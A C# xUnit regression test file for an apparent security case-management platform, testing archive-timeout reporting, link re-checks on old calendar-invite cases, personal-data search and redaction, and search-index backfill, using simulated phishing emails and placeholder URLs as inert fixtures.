using System.IO.Compression;
using System.Net;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.Data.Sqlite;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.DependencyInjection.Extensions;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using NineLives.Core.Configuration;
using NineLives.Core.Interfaces;
using NineLives.Core.Models;
using NineLives.Core.Serialization;
using NineLives.Core.Services;
using NineLives.Orchestrator.Persistence;
using NineLives.Security.Logging;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// Regression tests for every fault reproduced live in Test Round 8 against published v1.2.6.
/// </summary>
public sealed class Round8HardeningTests
{
    private const string ValidSessionKey = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU=";
    private const string AdminKey = "r8-admin-secret-0123456789abcdef01234567";
    private const string AnalystKey = "r8-analyst-secret-0123456789abcdef012345";
    private const string ViewerKey = "r8-viewer-secret-0123456789abcdef0123456";

    // =========================================================================
    // Fault 1: Fail-closed analysis timeout wording (unread files & next steps)
    // =========================================================================

    [Fact]
    public void ArchiveFiles_Timeout_ReportsTimedOutAndNamesUnreadFilesWithNextSteps()
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            for (var i = 0; i < 8; i++)
            {
                var entry = zip.CreateEntry($"part-{i:D2}.html");
                using var writer = new StreamWriter(entry.Open(), Encoding.UTF8);
                writer.Write($"<html><body>Part {i}</body></html>");
            }
        }

        // Start with an already-expired budget so extraction stops immediately due to time, not archive size limits.
        var expired = new AnalysisBudget { MaxDuration = TimeSpan.FromMilliseconds(-1) };
        var files = ArchiveFiles.Read(ArchiveFiles.Zip, "heavy-report.zip", ms.ToArray(), expired).ToList();

        Assert.Equal(8, files.Count);
        Assert.All(files, f =>
        {
            Assert.Null(f.Content);
            Assert.Equal(ArchiveProblem.TimedOut, f.Problem);
        });

        var descriptions = ArchiveFiles.DescribeProblems("heavy-report.zip", files).ToList();
        var finding = Assert.Single(descriptions);
        Assert.Contains("ran out of time", finding, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("part-00.html", finding, StringComparison.Ordinal);
        Assert.Contains("part-04.html", finding, StringComparison.Ordinal);
        Assert.Contains("and 3 more", finding, StringComparison.Ordinal);
        Assert.Contains("Re-upload when the server is less busy", finding, StringComparison.Ordinal);
        Assert.True(AnalysisGap.IsIn(finding));
        Assert.DoesNotContain("went beyond the limits", finding, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void StaticArtifactAnalyzer_TimeoutOnNestedArchive_DoesNotMislabelAsArchiveLimitOrCollapseNames()
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            for (var i = 0; i < 3; i++)
            {
                var entry = zip.CreateEntry($"doc-{i:D2}.txt");
                using var writer = new StreamWriter(entry.Open(), Encoding.UTF8);
                writer.Write($"hello {i}");
            }
        }

        var zipBytes = ms.ToArray();
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor());

        // Exercise the real analyzer timeout path on a ZIP archive using an expired AnalysisBudget
        var timedOutA = analyzer.Analyze("outer-a.zip", zipBytes, depth: 0, new AnalysisBudget { MaxDuration = TimeSpan.FromMilliseconds(-1) });
        var timedOutB = analyzer.Analyze("outer-b.zip", zipBytes, depth: 0, new AnalysisBudget { MaxDuration = TimeSpan.FromMilliseconds(-1) });
        Assert.NotEqual(ThreatVerdict.Benign, timedOutA.Verdict);
        Assert.Contains(timedOutA.Findings, f => f.Contains("ran out of time", StringComparison.OrdinalIgnoreCase) && f.Contains("doc-00.txt", StringComparison.Ordinal));
        Assert.DoesNotContain(timedOutA.Findings, f => f.Contains("went beyond the limits", StringComparison.OrdinalIgnoreCase));

        // CaseExplainer must keep distinct timed-out artifacts separate (never collapsing them into "(2 times)")
        var now = DateTimeOffset.UtcNow;
        var explained = CaseExplainer.Explain(new InvestigationCase(
            CaseId: "CASE-20261230-TIMEOUT1",
            Title: "Two timed-out archives",
            Source: InvestigationCase.UploadSource,
            SentinelIncidentId: null,
            SentinelIncidentNumber: null,
            SentinelSubscriptionId: null,
            SentinelResourceGroup: null,
            SentinelWorkspaceName: null,
            Severity: "Low",
            Status: CaseStatus.Open,
            CreatedBy: "analyst@contoso.example",
            CreatedAtUtc: now,
            UpdatedAtUtc: now,
            RiskScore: 0,
            Verdict: ThreatVerdict.Unknown,
            RawInput: "file:outer-a.zip sha256:0",
            ExtractedIocs: [],
            PhishingInspections: [],
            ArtifactAnalyses: [timedOutA, timedOutB],
            CyberbroReport: null,
            Chambers: []), now);
        Assert.Contains(explained.NotChecked, g => g.Contains("outer-a.zip", StringComparison.Ordinal));
        Assert.Contains(explained.NotChecked, g => g.Contains("outer-b.zip", StringComparison.Ordinal));
        Assert.DoesNotContain(explained.NotChecked, g => g.Contains("(2 times)", StringComparison.Ordinal));

        // Normal small zip finishes cleanly with zero timeout warnings
        var clean = analyzer.Analyze("small.zip", zipBytes);
        Assert.Equal(ThreatVerdict.Benign, clean.Verdict);
        Assert.DoesNotContain(clean.Findings, f => f.Contains("ran out of time", StringComparison.OrdinalIgnoreCase));
    }

    // =========================================================================
    // Fault 2: Pre-v1.2.4 .ics calendar invitations surfaced + Re-check Links
    // =========================================================================

    [Fact]
    public async Task PreV124CalendarInvites_AreCountedFilteredWarnedAndRecheckedWithoutLosingFirstDecision()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r8-ics-{Guid.NewGuid():N}.db");
        try
        {
            var stubInspector = new StubPhishingInspector(url => new PhishingInspectionResult(
                OriginalUrl: url,
                FinalUrl: "https://evil-calendar-phish.example/login",
                RedirectChain: [url, "https://evil-calendar-phish.example/login"],
                ResolvedIpAddresses: ["203.0.113.42"],
                TlsSubject: null,
                TlsIssuer: null,
                TlsValidFromUtc: null,
                TlsValidToUtc: null,
                IsPunycode: false,
                HttpStatusCode: 200,
                Findings: ["Suspicious sign-in form posts credentials externally."],
                RiskScore: 80,
                Verdict: ThreatVerdict.Malicious,
                InspectedAtUtc: DateTimeOffset.UtcNow));

            using var factory = CreateFactory(dbPath, services =>
            {
                services.RemoveAll<IPhishingInspector>();
                services.AddSingleton<IPhishingInspector>(stubInspector);
            });

            var store = factory.Services.GetRequiredService<IAuditAndCaseStore>();
            await store.InitializeAsync();

            var now = DateTimeOffset.UtcNow;
            var openIcs = MakeLegacyBenignIcsCase("CASE-20261201-ICSOPEN1", CaseStatus.Open, now.AddDays(-10));
            var closedResolution = new CaseResolution(
                CaseClassification.FalsePositive,
                "Looked benign under v1.2.3 before link checks.",
                "analyst@contoso.example",
                now.AddDays(-9))
            {
                Verdict = ThreatVerdict.Benign,
                RiskScore = 0
            };
            var closedIcs = MakeLegacyBenignIcsCase("CASE-20261201-ICSCLSD1", CaseStatus.Closed, now.AddDays(-10)) with
            {
                Resolution = closedResolution,
                FirstResolution = closedResolution
            };
            var normalBenign = new InvestigationCase(
                CaseId: "CASE-20261201-NORMAL01",
                Title: "Ordinary benign text",
                Source: "Manual",
                SentinelIncidentId: null,
                SentinelIncidentNumber: null,
                SentinelSubscriptionId: null,
                SentinelResourceGroup: null,
                SentinelWorkspaceName: null,
                Severity: "Informational",
                Status: CaseStatus.Open,
                CreatedBy: "analyst@contoso.example",
                CreatedAtUtc: now.AddDays(-10),
                UpdatedAtUtc: now.AddDays(-10),
                RiskScore: 0,
                Verdict: ThreatVerdict.Benign,
                RawInput: "all clear",
                ExtractedIocs: [],
                PhishingInspections: [],
                ArtifactAnalyses: [],
                CyberbroReport: null,
                Chambers: [],
                TriagedAtUtc: now.AddDays(-10));

            await store.SaveCaseAsync(openIcs);
            await store.SaveCaseAsync(closedIcs);
            await store.SaveCaseAsync(normalBenign);

            using var adminClient = factory.CreateClient();
            adminClient.DefaultRequestHeaders.Add("X-Api-Key", AdminKey);
            using var analystClient = factory.CreateClient();
            analystClient.DefaultRequestHeaders.Add("X-Api-Key", AnalystKey);
            using var viewerClient = factory.CreateClient();
            viewerClient.DefaultRequestHeaders.Add("X-Api-Key", ViewerKey);

            // Queue reports uncheckedCalendarInvites = 2 even when filtering active cases or onePerEmail=true
            var queueResp = await analystClient.GetAsync("/api/v1/cases/queue?status=active");
            Assert.Equal(HttpStatusCode.OK, queueResp.StatusCode);
            var queue = JsonSerializer.Deserialize(await queueResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(2, queue.UncheckedCalendarInvites);

            var onePerEmailResp = await analystClient.GetAsync("/api/v1/cases/queue?status=active&onePerEmail=true");
            Assert.Equal(HttpStatusCode.OK, onePerEmailResp.StatusCode);
            var onePerEmailQueue = JsonSerializer.Deserialize(await onePerEmailResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(2, onePerEmailQueue.UncheckedCalendarInvites);

            // System warnings surface the 2 pre-v1.2.4 .ics cases to PlatformAdmin
            var sysResp = await adminClient.GetAsync("/api/v1/system");
            Assert.Equal(HttpStatusCode.OK, sysResp.StatusCode);
            var sysJson = await sysResp.Content.ReadAsStringAsync();
            Assert.Contains("2 calendar invitations from before v1.2.4", sysJson, StringComparison.Ordinal);

            // needsRecheck=ics returns ONLY the 2 unchecked .ics cases (both open & closed with status=all)
            var filteredResp = await analystClient.GetAsync("/api/v1/cases/queue?status=all&needsRecheck=ics");
            Assert.Equal(HttpStatusCode.OK, filteredResp.StatusCode);
            var filtered = JsonSerializer.Deserialize(await filteredResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(2, filtered.Total);
            Assert.Contains(filtered.Cases, c => c.CaseId == openIcs.CaseId);
            Assert.Contains(filtered.Cases, c => c.CaseId == closedIcs.CaseId);
            Assert.DoesNotContain(filtered.Cases, c => c.CaseId == normalBenign.CaseId);

            // Unknown needsRecheck value is refused with 400
            var badFilterResp = await analystClient.GetAsync("/api/v1/cases/queue?status=all&needsRecheck=bogus");
            Assert.Equal(HttpStatusCode.BadRequest, badFilterResp.StatusCode);

            // SocViewer and inspect:url-only scoped key are both refused with 403 on recheck-links
            var viewerRecheck = await viewerClient.PostAsync($"/api/v1/cases/{closedIcs.CaseId}/recheck-links", null);
            Assert.Equal(HttpStatusCode.Forbidden, viewerRecheck.StatusCode);
            using var inspectOnlyClient = factory.CreateClient();
            inspectOnlyClient.DefaultRequestHeaders.Add("X-Api-Key", InspectOnlyKey);
            var inspectOnlyRecheck = await inspectOnlyClient.PostAsync($"/api/v1/cases/{closedIcs.CaseId}/recheck-links", null);
            Assert.Equal(HttpStatusCode.Forbidden, inspectOnlyRecheck.StatusCode);

            // Case with no HTTP/HTTPS links returns 400
            var noLinksResp = await analystClient.PostAsync($"/api/v1/cases/{normalBenign.CaseId}/recheck-links", null);
            Assert.Equal(HttpStatusCode.BadRequest, noLinksResp.StatusCode);

            // Re-checking the CLOSED pre-v1.2.4 .ics case updates verdict to Malicious while preserving status & firstResolution
            var recheckResp = await analystClient.PostAsync($"/api/v1/cases/{closedIcs.CaseId}/recheck-links", null);
            Assert.Equal(HttpStatusCode.OK, recheckResp.StatusCode);
            var rechecked = JsonSerializer.Deserialize(await recheckResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Equal(ThreatVerdict.Malicious, rechecked.Verdict);
            Assert.Equal(80, rechecked.RiskScore);
            Assert.Equal(CaseStatus.Closed, rechecked.Status);
            Assert.NotNull(rechecked.FirstResolution);
            Assert.Equal(CaseClassification.FalsePositive, rechecked.FirstResolution!.Classification);
            Assert.Equal(closedResolution.ClosedAtUtc, rechecked.FirstResolution.ClosedAtUtc);
            Assert.NotNull(rechecked.Resolution);
            Assert.Equal(CaseClassification.FalsePositive, rechecked.Resolution!.Classification);
            Assert.Contains(rechecked.Activity ?? [], a =>
                a.Summary.Contains("Re-checked 1 link: Malicious", StringComparison.Ordinal) &&
                (a.Comment?.Contains("previously closed as harmless", StringComparison.Ordinal) ?? false));

            // Count drops from 2 to 1
            var queueAfterResp = await analystClient.GetAsync("/api/v1/cases/queue?status=all&needsRecheck=ics");
            var queueAfter = JsonSerializer.Deserialize(await queueAfterResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(1, queueAfter.UncheckedCalendarInvites);
            Assert.Single(queueAfter.Cases);
            Assert.Equal(openIcs.CaseId, queueAfter.Cases[0].CaseId);

            // Audit ledger recorded case.links.rechecked and remains valid
            var verifyResp = await adminClient.GetAsync("/api/v1/audit/verify");
            var verify = JsonSerializer.Deserialize(await verifyResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.AuditVerificationResult)!;
            Assert.True(verify.IsValid);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    // =========================================================================
    // Fault 3: Privacy Officer full body/reply-to/rawInput search + open-case redaction
    // =========================================================================

    [Fact]
    public async Task PrivacyOfficer_SearchFindsEmailBodyReplyToAndRawInput_AndRedactionErasesPiiOnOpenProtectedCase()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r8-privacy-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            using var adminClient = factory.CreateClient();
            adminClient.DefaultRequestHeaders.Add("X-Api-Key", AdminKey);
            using var analystClient = factory.CreateClient();
            analystClient.DefaultRequestHeaders.Add("X-Api-Key", AnalystKey);

            // Check the identifier even if only the EMP- prefix is removed. ZQ cannot occur in a hex ID or timestamp.
            const string employeeId = "ZQ44912";
            // 1. Upload a reported email whose personal health details appear ONLY in the email body and Reply-To
            var eml =
                "From: clinic-portal@external-phish.example\r\n" +
                "Reply-To: cardiology-desk@clinic-support.example\r\n" +
                "To: employee@contoso.example\r\n" +
                "Subject: Appointment Confirmation\r\n" +
                "Date: Tue, 29 Dec 2026 11:00:00 +0000\r\n" +
                "Message-ID: <health-r8@external-phish.example>\r\n" +
                "Authentication-Results: mx.contoso.example; spf=fail; dmarc=fail\r\n" +
                "MIME-Version: 1.0\r\n" +
                "Content-Type: text/plain; charset=\"utf-8\"\r\n\r\n" +
                $"This appointment is for Sarah Jenkins regarding her cardiology follow-up (Employee #EMP-{employeeId}).\r\n" +
                "Review details at https://external-phish.example/portal/login\r\n";

            var uploadResp = await analystClient.PostAsync(
                "/api/v1/artifacts/analyze",
                new StringContent(
                    JsonSerializer.Serialize(
                        new AnalyzeSampleRequest("health-report.eml", Encoding.UTF8.GetBytes(eml), RunCyberbroHashLookup: false, RunPhishingInspection: false),
                        NineLivesJsonContext.Default.AnalyzeSampleRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.OK, uploadResp.StatusCode);
            var uploaded = JsonSerializer.Deserialize(await uploadResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.StaticArtifactAnalysisResult)!;
            var emailCaseId = uploaded.CaseId!;

            // Also create a manual case where a personal ID appears ONLY in rawInput
            var manualResp = await analystClient.PostAsync(
                "/api/v1/cases",
                new StringContent(
                    JsonSerializer.Serialize(
                        new CreateCaseRequest("Suspicious login alert", "User note: Patient MRN-99881 reported a bad link https://evil-r8.example/verify", null, "Medium", false, false, false),
                        NineLivesJsonContext.Default.CreateCaseRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.Created, manualResp.StatusCode);
            var manualCase = JsonSerializer.Deserialize(await manualResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            // Search finds email.text, email.replyTo, AND rawInput!
            foreach (var (term, expectedCaseId) in new[]
            {
                ("Sarah Jenkins", emailCaseId),
                (employeeId, emailCaseId),
                ("cardiology-desk@clinic-support.example", emailCaseId),
                ("MRN-99881", manualCase.CaseId)
            })
            {
                var qResp = await adminClient.GetAsync($"/api/v1/cases/queue?status=all&q={Uri.EscapeDataString(term)}");
                Assert.Equal(HttpStatusCode.OK, qResp.StatusCode);
                var q = JsonSerializer.Deserialize(await qResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
                Assert.Contains(q.Cases, c => c.CaseId == expectedCaseId);
            }

            // Attach an active Defender block, Defender exposure sighting, 1 removed + 1 non-removed email copy, and a Running chamber
            // so Delete Case is blocked by 409 CaseInUse, proving Redact Personal Data works while the case stays open and protected!
            var store = factory.Services.GetRequiredService<IAuditAndCaseStore>();
            var now = DateTimeOffset.UtcNow;
            var activeChamber = new DetonationChamber(
                ChamberId: "chm-r8-active",
                CaseId: emailCaseId,
                ContainerId: "ctr-r8-active",
                ContainerName: "ninelives-neko-r8",
                BrowserProfile: NekoBrowserProfile.Firefox,
                TargetUrl: "https://external-phish.example/portal/login",
                SampleSha256: null,
                AllocatedUdpStart: 59000,
                AllocatedUdpEnd: 59010,
                InternalEndpoint: "http://10.219.3.20:8080",
                AccessUrl: string.Empty,
                RoomPasswordHash: "hash",
                Status: ChamberStatus.Running,
                CreatedBy: "operator@contoso.example",
                CreatedAtUtc: now,
                ExpiresAtUtc: now.AddMinutes(15));
            await store.SaveChamberAsync(activeChamber);
            await store.UpdateCaseAsync(emailCaseId, c => c.WithChamber(activeChamber) with
            {
                Reporter = new CaseReporter("Sarah Jenkins", true, "Please check my cardiology email"),
                Exposure = new DefenderExposure(now, "analyst@contoso.example", 30, 1, 1, false,
                    [new DefenderSighting("Link in email", "LAPTOP-SJ01", "sarah.jenkins@contoso.example", "https://external-phish.example/portal/login", 1, now, now)]),
                EmailCopies = new EmailCopies(now, "analyst@contoso.example", 30, false,
                [
                    new EmailCopy("nmid-removed", "sarah.jenkins@contoso.example", "clinic-portal@external-phish.example", "Appointment Confirmation", now, "Inbox", [EmailMatch.Message], true, true)
                    {
                        RemovedAtUtc = now,
                        RemovedBy = "admin@contoso.example"
                    },
                    new EmailCopy("nmid-expired", "old-recipient@contoso.example", "clinic-portal@external-phish.example", "Appointment Confirmation", now.AddDays(-35), "Inbox", [EmailMatch.Message], true, true)
                    {
                        RemovedAtUtc = now.AddDays(-35),
                        RemovedBy = "admin@contoso.example"
                    },
                    new EmailCopy("nmid-untouched", "bystander@contoso.example", "clinic-portal@external-phish.example", "Appointment Confirmation", now, "Inbox", [EmailMatch.Message], true, true)
                ], NotSearched: [new DefenderSkippedIndicator("Appointment Confirmation", "Subject skipped")]),
                DefenderBlocks =
                [
                    new DefenderIndicatorBlock("https://external-phish.example/portal/login", IocType.Url, true, "ind-r8-1", "Block", now.AddDays(30), "admin@contoso.example", now)
                ]
            });

            // Verify Delete Case is refused with 409 CaseInUse
            var deleteResp = await adminClient.PostAsync(
                $"/api/v1/cases/{emailCaseId}/delete",
                new StringContent(JsonSerializer.Serialize(new DeleteCaseRequest("Privacy request #42"), NineLivesJsonContext.Default.DeleteCaseRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.Conflict, deleteResp.StatusCode);

            // Verify SocAnalyst gets 403 Forbidden on redact-personal-data
            var analystRedact = await analystClient.PostAsync(
                $"/api/v1/cases/{emailCaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy request #42"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.Forbidden, analystRedact.StatusCode);

            // PlatformAdmin redacts personal data on the OPEN case while keeping threat evidence & protections intact
            var redactResp = await adminClient.PostAsync(
                $"/api/v1/cases/{emailCaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy request #42"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, redactResp.StatusCode);
            var redacted = JsonSerializer.Deserialize(await redactResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            // Personal fields are gone
            Assert.Null(redacted.Reporter);
            Assert.Null(redacted.ReporterAnswer);
            Assert.Null(redacted.Exposure);
            Assert.Null(redacted.CampaignKey);
            Assert.Equal("Reported email (personal details removed)", redacted.Title);
            Assert.DoesNotContain(redacted.ExtractedIocs, i => i.Type == IocType.Email);
            Assert.All(redacted.ArtifactAnalyses.Where(a => a.Email is not null), a =>
            {
                Assert.Equal("[Redacted]", a.Email!.From);
                Assert.Equal("[Redacted]", a.Email.Subject);
                Assert.Null(a.Email.Text);
                Assert.Null(a.Email.ReplyTo);
                Assert.Null(a.Email.Recipients);
                Assert.Null(a.Email.SenderAddress);
                Assert.Null(a.Email.Fingerprint);
            });
            // Non-removed and expired (>30-day) mailbox copies are dropped; only the within-30-day removed copy is kept (with Sender/Subject/NotSearched scrubbed)
            Assert.NotNull(redacted.EmailCopies);
            Assert.Null(redacted.EmailCopies!.NotSearched);
            var keptCopy = Assert.Single(redacted.EmailCopies.Copies);
            Assert.Equal("nmid-removed", keptCopy.NetworkMessageId);
            Assert.Equal("[Redacted]", keptCopy.Sender);
            Assert.Equal("[Redacted]", keptCopy.Subject);

            // Full serialized case JSON and ArtifactAnalyses[].Findings must not leak sender, subject, Reply-To, MessageId, or expired copy
            var redactedJson = JsonSerializer.Serialize(redacted, NineLivesJsonContext.Default.InvestigationCase);
            foreach (var leaked in new[] { "clinic-portal@external-phish.example", "Appointment Confirmation", "cardiology-desk@clinic-support.example", "health-r8@external-phish.example", employeeId, "bystander@contoso.example", "old-recipient@contoso.example", "LAPTOP-SJ01" })
            {
                Assert.DoesNotContain(leaked, redactedJson, StringComparison.OrdinalIgnoreCase);
            }

            // Threat evidence, active Defender block, and running chamber are preserved intact
            Assert.Equal(CaseStatus.Open, redacted.Status);
            Assert.Contains(redacted.ExtractedIocs, i => i.Type == IocType.Url && i.Value == "https://external-phish.example/portal/login");
            Assert.Single(redacted.Chambers);
            Assert.Single(redacted.DefenderBlocks!);
            Assert.Equal("ind-r8-1", redacted.DefenderBlocks![0].IndicatorId);

            // Body text, employee ID, Reply-To, exposure device/user, and non-removed bystander are completely erased from search!
            foreach (var erased in new[] { employeeId, "cardiology", "cardiology-desk@clinic-support.example", "bystander@contoso.example", "LAPTOP-SJ01" })
            {
                var afterSearch = await adminClient.GetAsync($"/api/v1/cases/queue?status=all&q={Uri.EscapeDataString(erased)}");
                var afterQueue = JsonSerializer.Deserialize(await afterSearch.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
                Assert.DoesNotContain(afterQueue.Cases, c => c.CaseId == emailCaseId);
            }

            // Because the removed mailbox copy is still held for Defender return, searching its recipient still honestly finds the case
            var keptRecipientSearch = await adminClient.GetAsync("/api/v1/cases/queue?status=all&q=sarah.jenkins%40contoso.example");
            var keptRecipientQueue = JsonSerializer.Deserialize(await keptRecipientSearch.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Contains(keptRecipientQueue.Cases, c => c.CaseId == emailCaseId);

            // Once the removed mailbox copy is returned (or when no copy was removed), re-redacting erases the recipient completely too
            await store.UpdateCaseAsync(emailCaseId, c => c with { EmailCopies = null });
            var redactAgainResp = await adminClient.PostAsync(
                $"/api/v1/cases/{emailCaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy request #42 final"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, redactAgainResp.StatusCode);
            var afterFinalSearch = await adminClient.GetAsync("/api/v1/cases/queue?status=all&q=Sarah+Jenkins");
            var afterFinalQueue = JsonSerializer.Deserialize(await afterFinalSearch.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.DoesNotContain(afterFinalQueue.Cases, c => c.CaseId == emailCaseId);

            // Redact the manual case too and verify MRN-99881 is erased from rawInput and search
            var redactManualResp = await adminClient.PostAsync(
                $"/api/v1/cases/{manualCase.CaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy request #43"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, redactManualResp.StatusCode);
            var redactedManual = JsonSerializer.Deserialize(await redactManualResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Equal("[Personal details removed]", redactedManual.RawInput);
            Assert.Contains(redactedManual.ExtractedIocs, i => i.Type == IocType.Url && i.Value == "https://evil-r8.example/verify");

            var afterManualSearch = await adminClient.GetAsync("/api/v1/cases/queue?status=all&q=MRN-99881");
            var afterManualQueue = JsonSerializer.Deserialize(await afterManualSearch.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(0, afterManualQueue.Total);

            // Audit chain is valid and never leaked the sensitive email text
            var verifyResp = await adminClient.GetAsync("/api/v1/audit/verify");
            var verify = JsonSerializer.Deserialize(await verifyResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.AuditVerificationResult)!;
            Assert.True(verify.IsValid);

            var auditSearch = await adminClient.GetAsync("/api/v1/audit?q=Sarah+Jenkins");
            var auditJson = await auditSearch.Content.ReadAsStringAsync();
            Assert.Contains("\"totalMatching\":0", auditJson, StringComparison.Ordinal);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    [Fact]
    public async Task CaseIndex_BackfillsEmailBodyAndRawInputAutomaticallyOnUpgrade()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r8-backfill-{Guid.NewGuid():N}.db");
        try
        {
            var opts = Options.Create(new StorageOptions { SqliteConnectionString = $"Data Source={dbPath}", AuditLogExportPath = string.Empty });
            await using (var store1 = new SqliteAuditAndCaseStore(opts, new AuditHashChain(), NullLogger<SqliteAuditAndCaseStore>.Instance))
            {
                await store1.InitializeAsync();
                var now = DateTimeOffset.UtcNow;
                await store1.SaveCaseAsync(new InvestigationCase(
                    CaseId: "CASE-20261201-UPGR0001",
                    Title: "Pre-upgrade case",
                    Source: "Manual",
                    SentinelIncidentId: null,
                    SentinelIncidentNumber: null,
                    SentinelSubscriptionId: null,
                    SentinelResourceGroup: null,
                    SentinelWorkspaceName: null,
                    Severity: "Low",
                    Status: CaseStatus.Open,
                    CreatedBy: "analyst@contoso.example",
                    CreatedAtUtc: now,
                    UpdatedAtUtc: now,
                    RiskScore: 0,
                    Verdict: ThreatVerdict.Unknown,
                    RawInput: "Legacy pasted secret phrase: Zebra-Backfill-8812",
                    ExtractedIocs: [],
                    PhishingInspections: [],
                    ArtifactAnalyses: [],
                    CyberbroReport: null,
                    Chambers: []));
            }

            // Simulate a pre-v1.2.7 database whose triggers lack the rawInput/email.text clauses and whose case_values table lacks the row
            await using (var conn = new SqliteConnection($"Data Source={dbPath}"))
            {
                await conn.OpenAsync();
                await using var cmd = conn.CreateCommand();
                cmd.CommandText = """
                    DROP TRIGGER IF EXISTS case_values_added;
                    CREATE TRIGGER case_values_added AFTER INSERT ON cases BEGIN SELECT 1; END;
                    DELETE FROM case_values WHERE value = 'raw';
                    """;
                await cmd.ExecuteNonQueryAsync();
            }

            // Starting v1.2.7 detects the older trigger and automatically rebuilds case_values
            await using (var store2 = new SqliteAuditAndCaseStore(opts, new AuditHashChain(), NullLogger<SqliteAuditAndCaseStore>.Instance))
            {
                await store2.InitializeAsync();
                var found = await store2.QueryCasesAsync(new CaseQuery(Search: "Zebra-Backfill-8812"));
                var match = Assert.Single(found.Cases);
                Assert.Equal("CASE-20261201-UPGR0001", match.CaseId);
            }
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    private static InvestigationCase MakeLegacyBenignIcsCase(string caseId, CaseStatus status, DateTimeOffset createdAtUtc) =>
        new(
            CaseId: caseId,
            Title: "Suspicious file: invite.ics",
            Source: InvestigationCase.UploadSource,
            SentinelIncidentId: null,
            SentinelIncidentNumber: null,
            SentinelSubscriptionId: null,
            SentinelResourceGroup: null,
            SentinelWorkspaceName: null,
            Severity: "Informational",
            Status: status,
            CreatedBy: "soar@automation.ninelives.local",
            CreatedAtUtc: createdAtUtc,
            UpdatedAtUtc: createdAtUtc,
            RiskScore: 0,
            Verdict: ThreatVerdict.Benign,
            RawInput: "file:invite.ics sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            ExtractedIocs:
            [
                new ExtractedIoc(IocType.Sha256, new string('a', 64), new string('a', 64)),
                new ExtractedIoc(IocType.Url, "https://calendar-invite-phish.example/join", "hxxps://calendar-invite-phish[.]example/join")
            ],
            PhishingInspections: [],
            ArtifactAnalyses:
            [
                new StaticArtifactAnalysisResult(
                    FileName: "invite.ics",
                    SizeBytes: 256,
                    Sha256: new string('a', 64),
                    Sha1: new string('b', 40),
                    Md5: new string('c', 32),
                    DetectedFileType: "Calendar Invitation",
                    ShannonEntropy: 4.1,
                    IsHighEntropy: false,
                    MatchedRules: [],
                    CarvedIocs: [new ExtractedIoc(IocType.Url, "https://calendar-invite-phish.example/join", "hxxps://calendar-invite-phish[.]example/join")],
                    Findings: [],
                    RiskScore: 0,
                    Verdict: ThreatVerdict.Benign,
                    AnalyzedAtUtc: createdAtUtc)
            ],
            CyberbroReport: null,
            Chambers: [],
            TriagedAtUtc: createdAtUtc);

    private sealed class StubPhishingInspector(Func<string, PhishingInspectionResult> inspect) : IPhishingInspector
    {
        public Task<PhishingInspectionResult> InspectAsync(string url, CancellationToken ct = default) =>
            Task.FromResult(inspect(url));
    }

    [Fact]
